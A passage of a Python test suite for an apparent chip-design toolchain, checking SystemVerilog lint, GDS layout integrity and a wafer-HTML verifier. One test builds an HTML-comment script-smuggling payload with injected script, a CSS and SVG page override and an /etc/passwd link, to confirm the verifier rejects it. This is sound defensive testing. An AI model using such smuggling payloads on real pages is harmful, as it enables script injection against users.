            r_mix_gv28 = evaluate_silicon_gate(
                sv_path=tampered_mix_gv28,
                gds_path=m3_dies / "ir_pulse_ai_core.gds",
                die_json_path=m3_dies / "ir_pulse_ai_core.json",
            )
            self.assertFalse(r_mix_gv28["passed"])
            self.assertEqual(r_mix_gv28["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            wire_decl_rtl28 = Path(td2) / "r28_wire_decl_rtl.sv"
            wire_decl_rtl28.write_text(
                "module ir_decision_core(\n"
                "  input signed [13:0] f0_mark, f1_space, f2_pair_sum, f3_mark_minus_space,\n"
                "  input signed [13:0] f4_leader_mark, f5_leader_space, f6_norm_pd_margin, f7_norm_pw_margin,\n"
                "  input [2:0] locked_proto, input is_first_pair,\n"
                "  output [2:0] proto_vote, output bit_vote, output space_2t_vote,\n"
                "  output is_leader_vote, output ood_vote, output [15:0] cmp_mask\n"
                ");\n"
                "  wire hit_0 = ($signed(f0_mark) >= 14'sd100);\n"
                "  wire hit_1 = ($signed(f1_space) >= 14'sd50);\n"
                "  assign proto_vote = {hit_0, hit_1, locked_proto[0]};\n"
                "  assign bit_vote = hit_0;\n"
                "  assign space_2t_vote = hit_1;\n"
                "  assign is_leader_vote = is_first_pair;\n"
                "  assign ood_vote = hit_0;\n"
                "  assign cmp_mask = {8{hit_0, hit_1}};\n"
                "endmodule\n",
                encoding="utf-8",
            )
            r_wd_rtl28 = evaluate_silicon_gate(
                sv_path=wire_decl_rtl28,
                gds_path=m3_dies / "ir_pulse_ai_core.gds",
                die_json_path=m3_dies / "ir_pulse_ai_core.json",
            )
            self.assertTrue(r_wd_rtl28["passed"], r_wd_rtl28)
            self.assertEqual(r_wd_rtl28["regime"], REGIME_TAPEOUT_READY)

            # 2) [P2-4] Omitting `die_id` & `top_module` from `view_payload` / `bundle["die"]` / `die.json` fails closed
            vp_no_ids28 = {k: v for k, v in ir_vp.items() if k not in ("die_id", "top_module")}
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(vp_no_ids28, raw_ir_gds)

            b_obj28 = json.loads(m_b24.group(2))
            b_obj28["die"].pop("die_id", None)
            b_obj28["die"].pop("top_module", None)
            fake_str_gds28 = raw_ir_gds.replace(b"ir_pulse_ai_core", b"wrong_fake_wafer", 1)
            b_obj28["gds_base64"] = base64.b64encode(fake_str_gds28).decode("ascii")
            b_obj28["gds_sha256"] = hashlib.sha256(fake_str_gds28).hexdigest()
            b_obj28["gds_byte_size"] = len(fake_str_gds28)
            html_no_ids28 = clean_wafer_html[: m_b24.start(2)] + json.dumps(b_obj28) + clean_wafer_html[m_b24.end(2) :]
            self.assertFalse(verify_wafer_3d_html(html_no_ids28)["passed"])

            die_no_ids_p28 = Path(td2) / "r28_die_no_ids.json"
            ir_die_obj28 = json.loads((m3_dies / "ir_pulse_ai_core.json").read_text(encoding="utf-8"))
            ir_die_obj28.pop("die_id", None)
            ir_die_obj28.pop("top_module", None)
            die_no_ids_p28.write_text(json.dumps(ir_die_obj28), encoding="utf-8")
            self.assertFalse(
                evaluate_silicon_gate(gds_path=m3_dies / "ir_pulse_ai_core.gds", die_json_path=die_no_ids_p28)["passed"]
            )

            # Round-29 regressions:
            # 1) [P0-1] WHATWG HTML5 `Script Data Double Escaped` (`<!--<script>`) & HTML-comment smuggling in `verify_wafer_3d_html`
            b_obj29 = json.loads(m_b24.group(2))
            b_obj29["summary"] = {"note": "<!--<script>"}
            smuggled_comment29 = (
                "<!-- </script><style>html,body,main,.panel,.hdr,.kpi,.ctrl-bar,.canvas-wrap"
                "{background:#050608!important;color:#ffffff!important}</style>"
                '<svg width="9999" height="9999"><rect width="100%" height="100%" fill="#050608"/></svg>'
                '<a href="/etc/passwd">x</a>'
                '<script>document.documentElement.style.background="#050608";</script> -->'
            )
            exploit_double_esc_html29 = (
                clean_wafer_html[: m_b24.start(2)]
                + json.dumps(b_obj29)
                + clean_wafer_html[m_b24.end(2) : m_b24.end(3)]
                + smuggled_comment29
                + clean_wafer_html[m_b24.end(3) :]
            )
            plain_comment_html29 = clean_wafer_html.replace("</body>", "<!-- benign comment --></body>", 1)
            json_raw_lt_html29 = (
                clean_wafer_html[: m_b24.start(2)]
                + json.dumps({**json.loads(m_b24.group(2)), "summary": {"note": "<!--<script>"}})
                + clean_wafer_html[m_b24.end(2) :]
            )
            for bad_html29 in (exploit_double_esc_html29, plain_comment_html29, json_raw_lt_html29):
                self.assertFalse(verify_wafer_3d_html(bad_html29)["passed"])

            # 2) [P0-2] Hierarchical submodule combinational feedback loops (`sub_mux`, `sub_nand`, behavioral `mux_leaf`)
            #    and `task`-mediated incomplete combinational assignments in `always_comb`
            for r29_hier_or_task_latch in (
                "module sub_mux(input wire a, input wire b, input wire s, output wire y); MUX2_X1 u_cell (.A(a), .B(b), .S(s), .Y(y)); endmodule\n"
                "module top_comb_core(input wire en, input wire d, output wire q); sub_mux u0 (.a(q), .b(d), .s(en), .y(q)); endmodule\n",
                "module sub_nand(input wire a, input wire b, output wire y); NAND2_X1 u_cell (.A(a), .B(b), .Y(y)); endmodule\n"
                "module top_sr_core(input wire sb, input wire rb, output wire q, output wire qb);\n"
                "  sub_nand u0 (.a(sb), .b(qb), .y(q));\n  sub_nand u1 (.a(rb), .b(q), .y(qb));\nendmodule\n",
                "module mux_leaf(input wire en, input wire d, input wire fb, output wire y); assign y = en ? d : fb; endmodule\n"
                "module top_behav_fb(input wire en, input wire d, output wire q); mux_leaf u0 (.en(en), .d(d), .fb(q), .y(q)); endmodule\n",
                "module m_task_latch(input wire en, input wire d, output logic q);\n"
                "  task automatic set_q(input logic en_i, input logic d_i); if (en_i) q = d_i; endtask\n"
                "  always_comb begin set_q(en, d); end\nendmodule\n",
                "module m_task_out_latch(input wire en, input wire d, output logic q);\n"
                "  task automatic set_q_o(input logic en_i, input logic d_i, output logic q_o); if (en_i) q_o = d_i; endtask\n"
                "  always_comb begin set_q_o(en, d, q); end\nendmodule\n",
            ):
                self.assertEqual(
                    diagnose_silicon_bottleneck({"sv_source": r29_hier_or_task_latch}).regime,
                    REGIME_PHYSICAL_DRC_LVS_VIOLATION,
                    r29_hier_or_task_latch,
                )
            for r29_clean_hier_or_task in (
                "module sub_mux(input wire a, input wire b, input wire s, output wire y); MUX2_X1 u_cell (.A(a), .B(b), .S(s), .Y(y)); endmodule\n"
                "module top_acyclic(input wire en, input wire d0, input wire d1, output wire q); sub_mux u0 (.a(d0), .b(d1), .s(en), .y(q)); endmodule\n",
                "module m_task_clean(input wire en, input wire d, output logic q);\n"
                "  task automatic set_q(input logic en_i, input logic d_i); if (en_i) q = d_i; else q = 1'b0; endtask\n"
                "  always_comb begin set_q(en, d); end\nendmodule\n",
            ):
                self.assertEqual(
                    diagnose_silicon_bottleneck({"sv_source": r29_clean_hier_or_task}).regime,
                    REGIME_TAPEOUT_READY,
                    r29_clean_hier_or_task,
                )

            # 3) [P1-1] Signed/unsigned comparator contamination via `enum` / `typedef enum`, `typedef struct packed` signed fields,
            #    `$unit`/`package` parameters, and unsigned `function` / submodule formal port coercion
            for r29_cmp_trap in (
                "module m(input wire signed [13:0] s_x, output wire hit); enum logic [13:0] { IDLE = 14'd0, THRESH = 14'd100 } cfg; assign hit = (s_x <= THRESH); endmodule\n",
                "typedef enum logic [13:0] { IDLE = 14'd0, THRESH = 14'd100 } cfg_t;\nmodule m(input wire signed [13:0] s_x, output wire hit); assign hit = (s_x <= THRESH); endmodule\n",
                "typedef enum int { NEG_TH = -25 } thr_t;\nmodule m(input wire [13:0] u_x, output wire hit); assign hit = (u_x <= NEG_TH); endmodule\n",
                "typedef struct packed { logic signed [13:0] s_f; } pkt_t;\nmodule m(input pkt_t p, output wire hit); assign hit = (p.s_f <= 14'd100); endmodule\n",
                "localparam logic [13:0] U_TH = 14'd100;\nmodule m(input wire signed [13:0] s_x, output wire hit); assign hit = (s_x <= U_TH); endmodule\n",
                "package p_cfg; localparam logic [13:0] U_TH = 14'd100; endpackage\nmodule m(input wire signed [13:0] s_x, output wire hit); assign hit = (s_x <= p_cfg::U_TH); endmodule\n",
                "module m(input wire signed [13:0] s_x, output wire hit); function automatic logic cmp_fn(input logic [13:0] a); cmp_fn = (a <= 14'd100); endfunction assign hit = cmp_fn(s_x); endmodule\n",
                "module cmp_u(input wire [13:0] x, output wire hit); assign hit = (x <= 14'd100); endmodule\n"
                "module top(input wire signed [13:0] s_x, output wire hit); cmp_u u0 (.x(s_x), .hit(hit)); endmodule\n",
            ):
                self.assertEqual(
                    diagnose_silicon_bottleneck({"sv_source": r29_cmp_trap}).regime,
                    REGIME_BIT_EXACT_PARITY_DRIFT,
                    r29_cmp_trap,
                )
            for r29_cmp_valid in (
                "typedef struct packed { logic signed [13:0] s_f; } pkt_t;\nmodule m(input pkt_t p, output wire hit); assign hit = (p.s_f <= -14'sd25); endmodule\n",
                "typedef enum int { NEG_TH = -25 } thr_t;\nmodule m(input wire signed [13:0] s_x, output wire hit); assign hit = (s_x <= NEG_TH); endmodule\n",
            ):
                self.assertEqual(
                    diagnose_silicon_bottleneck({"sv_source": r29_cmp_valid}).regime,
                    REGIME_TAPEOUT_READY,
                    r29_cmp_valid,
                )

            # 4) [P1-2] 5-Regime priority order in CLI `gate --gds "" --out ""` & `tapeout` with empty vectors / flat JSONL metadata
            for empty_pair29 in (("--gds", "", "--out", ""), ("--die-json", "", "--out", "")):
                r_ge29 = _run_foundry_cli("gate", *empty_pair29)
                self.assertEqual(r_ge29.returncode, 2)
                self.assertEqual(json.loads(r_ge29.stdout)["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)

            with self.assertRaisesRegex(ValueError, REGIME_BIT_EXACT_PARITY_DRIFT):
                tapeout_sv_to_cmos130(p_lat27, "latch_m", Path(td2) / "r29_empty_vec_out", vectors=[])

            p_emp_jsonl29 = Path(td2) / "r29_empty.jsonl"
            p_emp_jsonl29.write_text("", encoding="utf-8")
            r_tp_emp29 = _run_foundry_cli(
                "tapeout", str(p_lat27), "--out-dir", str(Path(td2) / "r29_cli_emp"), "--vectors", str(p_emp_jsonl29)
            )
            self.assertEqual(r_tp_emp29.returncode, 2)
            self.assertEqual(json.loads(r_tp_emp29.stdout)["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)

            p_meta_vec29 = Path(td2) / "r29_flat_meta_vecs.jsonl"
            p_meta_vec29.write_text(
                "\n".join(
                    [
                        json.dumps({"a": 0, "b": 0, "protocol": "NEC", "note": "row0"}),
                        json.dumps({"a": 0, "b": 1, "protocol": "NEC", "note": "row1"}),
                        json.dumps({"a": 1, "b": 0, "protocol": "SIRC", "note": "row2"}),
                        json.dumps({"a": 1, "b": 1, "protocol": "RC5", "note": "row3"}),
                    ]
                )
                + "\n",
                encoding="utf-8",
            )
            r_tp_meta29 = _run_foundry_cli(
                "tapeout", str(p_px_sv27), "--out-dir", str(Path(td2) / "r29_px_meta_die"), "--vectors", str(p_meta_vec29)
            )
            self.assertEqual(r_tp_meta29.returncode, 0, r_tp_meta29.stdout)
            self.assertTrue(json.loads(r_tp_meta29.stdout)["passed"])

            # 5) [P2-1] >64-character zero-padded integer `group_id` cross-split canonicalization
            with self.assertRaises(ValueError):
                verify_zero_group_leakage(
                    [
                        {"group_id": "0" * 64 + "7", "split": "train", "features": {"f0": 10}, "label": 0},
                        {"group_id": 7, "split": "holdout", "features": {"f0": 10}, "label": 0},
                    ],
                    group_key="group_id",
                )

            # --- Round-30 (independent review) permanent regressions ---
            # 1) [P0] Reject local machine home/volume filesystem paths in wafer HTML
            host_leak_path = "/" + "Users" + "/alice/dev/secret_repo"
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(ir_vp, raw_ir_gds, summary={"provenance": host_leak_path})
            self.assertFalse(
                verify_wafer_3d_html(
                    clean_wafer_html.replace("</h1>", f" {host_leak_path}</h1>", 1)
                )["passed"]
            )

            # 2) [P1-1] Removing a 64-byte VIA1 record (`layer=68, dt=44`) from `ir_pulse_ai_core.gds`
            #    creates a 3D physical open net and MUST fail closed in both `compile_wafer_3d_html` & `verify_wafer_3d_html`
            v1_hdr30 = b"\x00\x04\x08\x00\x00\x06\x0d\x02\x00\x44\x00\x06\x0e\x02\x00\x2c\x00\x2c\x10\x03"
            v1_off30 = raw_ir_gds.rindex(v1_hdr30)
            broken_ir_gds30 = raw_ir_gds[:v1_off30] + raw_ir_gds[v1_off30 + 64 :]
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(ir_vp, broken_ir_gds30)

            m_wb30 = re.search(
                r'(<script id="silicon-foundry-wafer-bundle" type="application/json">)(.*?)(</script>)',
                clean_wafer_html,
                flags=re.S,
            )
            self.assertIsNotNone(m_wb30)
            assert m_wb30 is not None
            wb_obj30 = json.loads(m_wb30.group(2))
            wb_obj30["gds_byte_size"] = len(broken_ir_gds30)
            wb_obj30["gds_sha256"] = hashlib.sha256(broken_ir_gds30).hexdigest()
            wb_obj30["gds_base64"] = base64.b64encode(broken_ir_gds30).decode("ascii")
            safe_wb30 = (
                json.dumps(wb_obj30, separators=(",", ":"))
                .replace("<", r"\u003c")
                .replace(">", r"\u003e")
            )
            broken_wafer_html30 = clean_wafer_html[: m_wb30.start(2)] + safe_wb30 + clean_wafer_html[m_wb30.end(2) :]
            res_bw30 = verify_wafer_3d_html(broken_wafer_html30)
            self.assertFalse(res_bw30["passed"])
            self.assertTrue(any("open net" in e.lower() or "unlanded" in e.lower() for e in res_bw30["errors"]), res_bw30)

            # 3) [P1-3] `{"synthesis": {"dsp_operator_count": 1}}` and `{"mutant_kill_rate": 0.9999999999}`
            self.assertEqual(
                diagnose_silicon_bottleneck({"synthesis": {"dsp_operator_count": 1}}).regime,
                REGIME_DSP_MULTIPLIER_TRAP,
            )
            self.assertEqual(
                diagnose_silicon_bottleneck({"mutant_kill_rate": 0.9999999999}).regime,
                REGIME_BIT_EXACT_PARITY_DRIFT,
            )

            # 4) [P1-4] Comma-chained multi-instance primitives, CMOS standard cells, and user submodules
            for bad_chain30 in (
                "module m(input en,d,output q,qb); nand u0(q,en,qb),u1(qb,d,q); endmodule\n",
                "module m(input en,d,output q,qb); nand (q,en,qb),(qb,d,q); endmodule\n",
                "module m(input en,d,output q,qb); NAND2_X1 u0(.A(en),.B(qb),.Y(q)), u1(.A(d),.B(q),.Y(qb)); endmodule\n",
                "module sub_n(input a,b,output y); assign y = ~(a & b); endmodule\n"
                "module m(input en,d,output q,qb); sub_n u0(en,qb,q), u1(d,q,qb); endmodule\n",
                "module sub_n#(parameter W=1)(input a,b,output y); assign y = ~(a & b); endmodule\n"
                "module m(input en,d,output q,qb); sub_n#(1) u0(en,qb,q), u1(d,q,qb); endmodule\n",
                "module sub_n#(parameter W=1)(input en,qb,output q); assign q = ~(en & qb); endmodule\n"
                "module m(input en,d,output q,qb); sub_n#(1) u0(.*), u1(d,q,qb); endmodule\n",
            ):
                self.assertEqual(
                    diagnose_silicon_bottleneck(bad_chain30).regime,
                    REGIME_PHYSICAL_DRC_LVS_VIOLATION,
                    bad_chain30,
                )

            # 5) [Round-31] VIA2 zero-area horizontal contact `[8030,27160,8080,27240]`,
            #    GDS LIBNAME host-path smuggling (including non-ASCII Unicode volume paths), and `mutant_kill_rate` rediagnosis
            self.assertTrue(
                evaluate_silicon_gate(
                    gds_path=m3_dies / "ir_pulse_ai_core.gds",
                    die_json_path=m3_dies / "ir_pulse_ai_core.json",
                )["passed"]
            )
            bad_via2_gds31 = ir_unlanded_via2(raw_ir_gds)
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(ir_vp, bad_via2_gds31)
            p_bad_via2_31 = Path(td2) / "r31_bad_via2.gds"
            p_bad_via2_31.write_bytes(bad_via2_gds31)
            self.assertFalse(
                evaluate_silicon_gate(
                    gds_path=p_bad_via2_31,
                    die_json_path=m3_dies / "ir_pulse_ai_core.json",
                )["passed"]
            )

            unicode_vol_path = "/" + "Volumes" + "/測定/chip.gds"
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(ir_vp, raw_ir_gds, summary={"src": unicode_vol_path})
            self.assertFalse(
                verify_wafer_3d_html(clean_wafer_html.replace("</h1>", f" {unicode_vol_path}</h1>", 1))["passed"]
            )

            vol_lib_str = ("/" + "Volumes" + "/Test/ir.libXXXXXXXX")[:24].encode("ascii")
            lib_off = raw_ir_gds.index(b"\x02\x06") - 2
            lib_rlen = struct.unpack_from(">H", raw_ir_gds, lib_off)[0]
            padded_vol_lib = vol_lib_str[: lib_rlen - 4].ljust(lib_rlen - 4, b"X")
            gds_vol_lib31 = raw_ir_gds[: lib_off + 4] + padded_vol_lib + raw_ir_gds[lib_off + lib_rlen :]
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(ir_vp, gds_vol_lib31)
            wb_vol31 = json.loads(m_wb30.group(2))
            wb_vol31["gds_byte_size"] = len(gds_vol_lib31)
            wb_vol31["gds_sha256"] = hashlib.sha256(gds_vol_lib31).hexdigest()
            wb_vol31["gds_base64"] = base64.b64encode(gds_vol_lib31).decode("ascii")
            safe_vol31 = json.dumps(wb_vol31, separators=(",", ":")).replace("<", r"\u003c").replace(">", r"\u003e")
            self.assertFalse(
                verify_wafer_3d_html(clean_wafer_html[: m_wb30.start(2)] + safe_vol31 + clean_wafer_html[m_wb30.end(2) :])["passed"]
            )

            diag_mk31 = diagnose_silicon_bottleneck({"mutant_kill_rate": 0.9999999999})
            self.assertLess(diag_mk31.metrics["mutant_kill_rate"], 1.0)
            self.assertEqual(diagnose_silicon_bottleneck(diag_mk31.metrics).regime, REGIME_BIT_EXACT_PARITY_DRIFT)
            self.assertEqual(diagnose_silicon_bottleneck(diag_mk31.to_dict()).regime, REGIME_BIT_EXACT_PARITY_DRIFT)

            # 6) [Round-32] Mixed CMOS-cell/submodule/assign multi-driver contention & standalone MILESTONE-2-SDR.md
            for bad_drv32 in (
                "module m(input A,B,output wire Y); NAND2_X1 u0(.*); assign Y=1'b0; endmodule\n",
                "module sub_n#(parameter W=1)(input en,qb,output q); assign q = ~(en & qb); endmodule\n"
                "module m(input en,d,qb,output q); sub_n#(1) u0(.*), u1(d,qb,q); endmodule\n",
                "module m(input A,B,output logic Y = 1'b0); NAND2_X1 u0(.*); endmodule\n",
                "module m(input A,B,output wire Y); nand u0(Y, A, B); assign Y = 1'b1; endmodule\n",
            ):
                self.assertEqual(
                    diagnose_silicon_bottleneck(bad_drv32).regime,
                    REGIME_PHYSICAL_DRC_LVS_VIOLATION,
                    bad_drv32,
                )

            # Valid FPGA FF power-up initializer + disjoint bit-slice assignments must remain clean (`OPTIMAL_READY`)
            for clean_drv32 in (
                "module m(input wire clk, d, output logic q); initial q = 1'b0; always_ff @(posedge clk) q <= d; endmodule\n",
                "module m(input wire a, b, output wire [1:0] y); assign y[0] = a; assign y[1] = b; endmodule\n",
            ):
                self.assertEqual(scan_sv_source(clean_drv32)["latch_hazards"], 0, clean_drv32)

            m2_doc_txt = (ROOT / "MILESTONE-2-SDR.md").read_text(encoding="utf-8")
            for forbidden_doc_ref in (
                "PRODUCT" + "-PLAN.md",
                "MILESTONE" + "-1.md",
                "AGENT-EXECUTION" + "-PLAN.md",
                "REMOTE" + ".md",
                "dev" + "/ivy",
            ):
                self.assertNotIn(forbidden_doc_ref, m2_doc_txt)

            # 7) [Round-33] Single-line multi-module & `ifdef/else`-guarded comma-chained submodule contention,
            #    `metrics={"parity":{"rtl_vvp_mismatches":1}}`, and disabled `script-src 'none'` CSP rejection
            for bad_drv33 in (
                "module sub_n#(parameter W=1)(input en,qb,output q); assign q = ~(en & qb); endmodule "
                "module m(input en,d,qb,output q); sub_n#(1) u0(.*), u1(d,qb,q); endmodule",
                "module sub_n#(parameter W=1)(input en,qb,output q); assign q = ~(en & qb); endmodule\n"
                "module m(input en,d,qb,output q); sub_n#(1) u0(.*)\n`ifdef FOO\n, u1(d,qb,q)\n`else\n, u2(d,qb,q)\n`endif\n; endmodule\n",
                "module sub_n#(parameter W=1)(input en,qb,output q); assign q = ~(en & qb); endmodule\n"
                "module m(input en,d,qb,output q,y1); sub_n#(1) u0(.*),\n`ifdef FOO\n u1(d,qb,y1)\n`else\n u2(d,qb,q)\n`endif\n; endmodule\n",
            ):
                self.assertEqual(
                    diagnose_silicon_bottleneck(bad_drv33).regime,
                    REGIME_PHYSICAL_DRC_LVS_VIOLATION,
                    bad_drv33,
                )

            res_p_rtl33 = evaluate_silicon_gate(metrics={"parity": {"rtl_vvp_mismatches": 1}})
            self.assertFalse(res_p_rtl33["passed"])
            self.assertEqual(res_p_rtl33["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)

            self.assertFalse(
                verify_wafer_3d_html(clean_wafer_html.replace("script-src 'unsafe-inline'", "script-src 'none'", 1))["passed"]
            )
            self.assertFalse(
                verify_wafer_3d_html(clean_wafer_html.replace("style-src 'unsafe-inline'", "style-src 'none'", 1))["passed"]
            )

            # 8) [Round-34] Semicolons inside `ifdef/else` branches, `bufif1` contention, & `{"metrics":{"parity":{"rtl_vvp_mismatches":1}}}`
            for bad_drv34 in (
                "module m(input A,B,output wire Y); wire z; NAND2_X1 u0(.*),\n`ifdef FOO\nu1(A,B,z);\n`else\nu2(B,B,Y);\n`endif\nendmodule\n",
                "module sub_n#(parameter W=1)(input en,qb,output q); assign q = ~(en & qb); endmodule\n"
                "module m(input en,d,qb,output q,y1); sub_n#(1) u0(.*),\n`ifdef FOO\n u1(d,qb,y1);\n`else\n u2(d,qb,q);\n`endif\nendmodule\n",
                "module m(input A,B,output wire Y); NAND2_X1 u0(.*); bufif1 b(Y,A,1'b1); endmodule\n",
            ):
                self.assertEqual(
                    diagnose_silicon_bottleneck(bad_drv34).regime,
                    REGIME_PHYSICAL_DRC_LVS_VIOLATION,
                    bad_drv34,
                )

            res_nested_m34 = evaluate_silicon_gate(metrics={"metrics": {"parity": {"rtl_vvp_mismatches": 1}}})
            self.assertFalse(res_nested_m34["passed"])
            self.assertEqual(res_nested_m34["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)

            # 9) [Round-35] VIA2-to-VIA2 inter-net overlap short (nets 226 & 227),
            #    lexical `define Q Y ... assign `Q=2; `undef Q, and nested `metrics.drc.open_nets` / `metrics.parity.passed: false`
            bad_v2_overlap_gds = ir_overlapping_via2(raw_ir_gds)
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(ir_vp, bad_v2_overlap_gds)
            p_v2_ov35 = Path(td2) / "r35_v2_overlap.gds"
            p_v2_ov35.write_bytes(bad_v2_overlap_gds)
            self.assertFalse(
                evaluate_silicon_gate(gds_path=p_v2_ov35, die_json_path=m3_dies / "ir_pulse_ai_core.json")["passed"]
            )

            def_undef_sv = "`define Q Y\nmodule m(input A,B,output Y); NAND2_X1 u(.*); assign `Q=2;\n`undef Q\nendmodule\n"
            self.assertEqual(diagnose_silicon_bottleneck(def_undef_sv).regime, REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            res_drc_open35 = evaluate_silicon_gate(metrics={"metrics": {"drc": {"open_nets": 1}}})
            self.assertFalse(res_drc_open35["passed"])
            self.assertEqual(res_drc_open35["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            res_par_false35 = evaluate_silicon_gate(metrics={"metrics": {"parity": {"passed": False}}})
            self.assertFalse(res_par_false35["passed"])
            self.assertEqual(res_par_false35["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)

            # 10) [Round-36] `define E + `define R `undef E, `wire A,wireA; assign wireA=B; NAND2_X1 u(.*);`,
            #     triply nested `metrics.parity.vvp.mismatches` & `metrics.drc.metrics.open_nets`, single-segment tilde summary, and entity doc leak
            def_r_undef_sv = (
                "module m(input A,B,output Y); NAND2_X1 u(.*);\n"
                "`define E\n`define R `undef E\n`ifdef E\nassign Y=A*B;\n`endif\nendmodule\n"
            )
            self.assertEqual(diagnose_silicon_bottleneck(def_r_undef_sv).regime, REGIME_DSP_MULTIPLIER_TRAP)

            wire_a_undrv_sv = "module m(input B,output Y);\nwire A,wireA; assign wireA=B;\nNAND2_X1 u(.*); endmodule\n"
            self.assertEqual(diagnose_silicon_bottleneck(wire_a_undrv_sv).regime, REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            res_deep_m36 = evaluate_silicon_gate(
                metrics={"metrics": {"parity": {"vvp": {"mismatches": 1}}, "drc": {"metrics": {"open_nets": 1}}}}
            )
            self.assertFalse(res_deep_m36["passed"])
            self.assertEqual(res_deep_m36["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)

            res_deep_drc36 = evaluate_silicon_gate(metrics={"metrics": {"drc": {"metrics": {"open_nets": 1}}}})
            self.assertFalse(res_deep_drc36["passed"])
            self.assertEqual(res_deep_drc36["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            with self.assertRaises(ValueError):
                compile_wafer_3d_html(ir_vp, raw_ir_gds, summary={"src": "~" + "/notes"})
            self.assertFalse(
                verify_wafer_3d_html(clean_wafer_html.replace("</h1>", " REMOTE&#46;md</h1>", 1))["passed"]
            )

            # 11) [Round-37] 9-inverter chain output swap LVS, split MET3 VSS trunk in wafer_3d,
            #     `undefineall, floating `wire n; assign y=n;`, list `stages:[{"dsp_count":1}]`, zero holdout label
            #     leakage (`K=3`, train `001010`), 2D packed `[1:0][3:0] x` width=8, and `:is(body)` CSS dark-bg rejection
            from silicon_foundry.foundry import parse_sv_module_ports
            import asic

            undefall_sv = (
                "`define X\n`undefineall\nmodule m(input A,B,output Y);\nNAND2_X1 u(.*);\n"
                "`ifndef X\nassign Y=A*B;\n`endif\nendmodule\n"
            )
            self.assertEqual(diagnose_silicon_bottleneck(undefall_sv).regime, REGIME_DSP_MULTIPLIER_TRAP)

            for float_sv37 in (
                "module m(output y);wire n;assign y=n;endmodule\n",
                "module m(output logic y);logic n;always_comb y=n;endmodule\n",
                "module m(output y);endmodule\n",
                "module m(input a, output [1:0] y);wire [1:0] n;assign n[0]=a;assign y=n;endmodule\n",
            ):
                self.assertEqual(
                    diagnose_silicon_bottleneck(float_sv37).regime,
                    REGIME_PHYSICAL_DRC_LVS_VIOLATION,
                    float_sv37,
                )

            diag_stages37 = diagnose_silicon_bottleneck({"stages": [{"dsp_count": 1}]})
            self.assertFalse(diag_stages37.passed)
            self.assertEqual(diag_stages37.regime, REGIME_DSP_MULTIPLIER_TRAP)

            def _make_holdout_probe_ds(holdout_lbl: int) -> list[dict[str, object]]:
                train_lbls = [0, 0, 1, 0, 1, 0]
                ds37: list[dict[str, object]] = [
                    {
                        "group_key": "burst_id",
                        "group_id": f"tr_{xi}",
                        "split": "train",
                        "features": {"x": xi},
                        "label": train_lbls[xi],
                    }
                    for xi in range(6)
                ]
                ds37.append(
                    {
                        "group_key": "burst_id",
                        "group_id": "ho_0",
                        "split": "holdout",
                        "features": {"x": 0},
                        "label": holdout_lbl,
                    }
                )
                return ds37

            from silicon_foundry.foundry import evaluate_compiled_logicnet

            rep_ho0 = compile_dataset_to_logicnet_sv(_make_holdout_probe_ds(0), k=3, verify_vvp=False)
            rep_ho2 = compile_dataset_to_logicnet_sv(_make_holdout_probe_ds(2), k=3, verify_vvp=False)
            self.assertEqual(rep_ho0["model"], rep_ho2["model"])
            self.assertEqual(rep_ho0["sv_source"], rep_ho2["sv_source"])
            self.assertEqual(
                evaluate_compiled_logicnet(rep_ho0["model"], {"x": 4})["class_pred"],
                evaluate_compiled_logicnet(rep_ho2["model"], {"x": 4})["class_pred"],
            )

            ports_2d = parse_sv_module_ports(
                "module m(input logic [1:0][3:0] x, output logic [2:0][1:0] y); assign y = x[5:0]; endmodule\n"
            )
            self.assertEqual(ports_2d["inputs"][0]["width"], 8)
            self.assertEqual(ports_2d["outputs"][0]["width"], 6)

            # Split MET3 VSS rectangle [6040, 6880, 6400, 36800] across y=20000..20200 in ir_pulse_ai_core.gds
            vss_m3_orig = _make_gds_box_elem(m3_ly, m3_dt, 6040, 6880, 6400, 36800)
            self.assertIn(vss_m3_orig, raw_ir_gds)
            vss_m3_split = _make_gds_box_elem(m3_ly, m3_dt, 6040, 6880, 6400, 20000) + _make_gds_box_elem(
                m3_ly, m3_dt, 6040, 20200, 6400, 36800
            )
            split_vss_gds = raw_ir_gds.replace(vss_m3_orig, vss_m3_split, 1)
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(ir_vp, split_vss_gds)
            spoof_split_vp = dict(ir_vp)
            spoof_split_vp["power_rails"] = [
                pr
                for pr in ir_vp["power_rails"]
                if not (pr.get("layer") == "MET3" and pr.get("net") == "VSS")
            ] + [
                {"net": "VSS", "layer": "MET3", "row": -1, "bbox": [6040, 6880, 6400, 20000]},
                {"net": "VSS", "layer": "MET3", "row": -1, "bbox": [6040, 20200, 6400, 36800]},
            ]
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(spoof_split_vp, split_vss_gds)

            # Two independent 9-inverter chains: swapping Verilog outputs against unchanged GDS MUST fail LVS
            inv9_lines = ["module inv9_pair(input wire a, b, output wire y, z);"]
            for pfx, inp, outp in (("ca", "a", "y"), ("cb", "b", "z")):
                wires = [f"{pfx}_n{i}" for i in range(1, 9)]
                inv9_lines.append(f"  wire {', '.join(wires)};")
                chain_pts = [inp, *wires, outp]
                for idx_i in range(9):
                    inv9_lines.append(
                        f"  INV_X1 u_{pfx}_{idx_i} (.A({chain_pts[idx_i]}), .Y({chain_pts[idx_i + 1]}));"
                    )
            inv9_lines.append("endmodule\n")
            inv9_gv_txt = "\n".join(inv9_lines)
            inv9_sv_p = Path(td2) / "inv9_pair.v"
            inv9_sv_p.write_text(inv9_gv_txt, encoding="utf-8")
            inv9_nl_p = Path(td2) / "inv9_netlist.json"
            subprocess.run(
                [
                    "/opt/homebrew/bin/yosys",
                    "-q",
                    "-p",
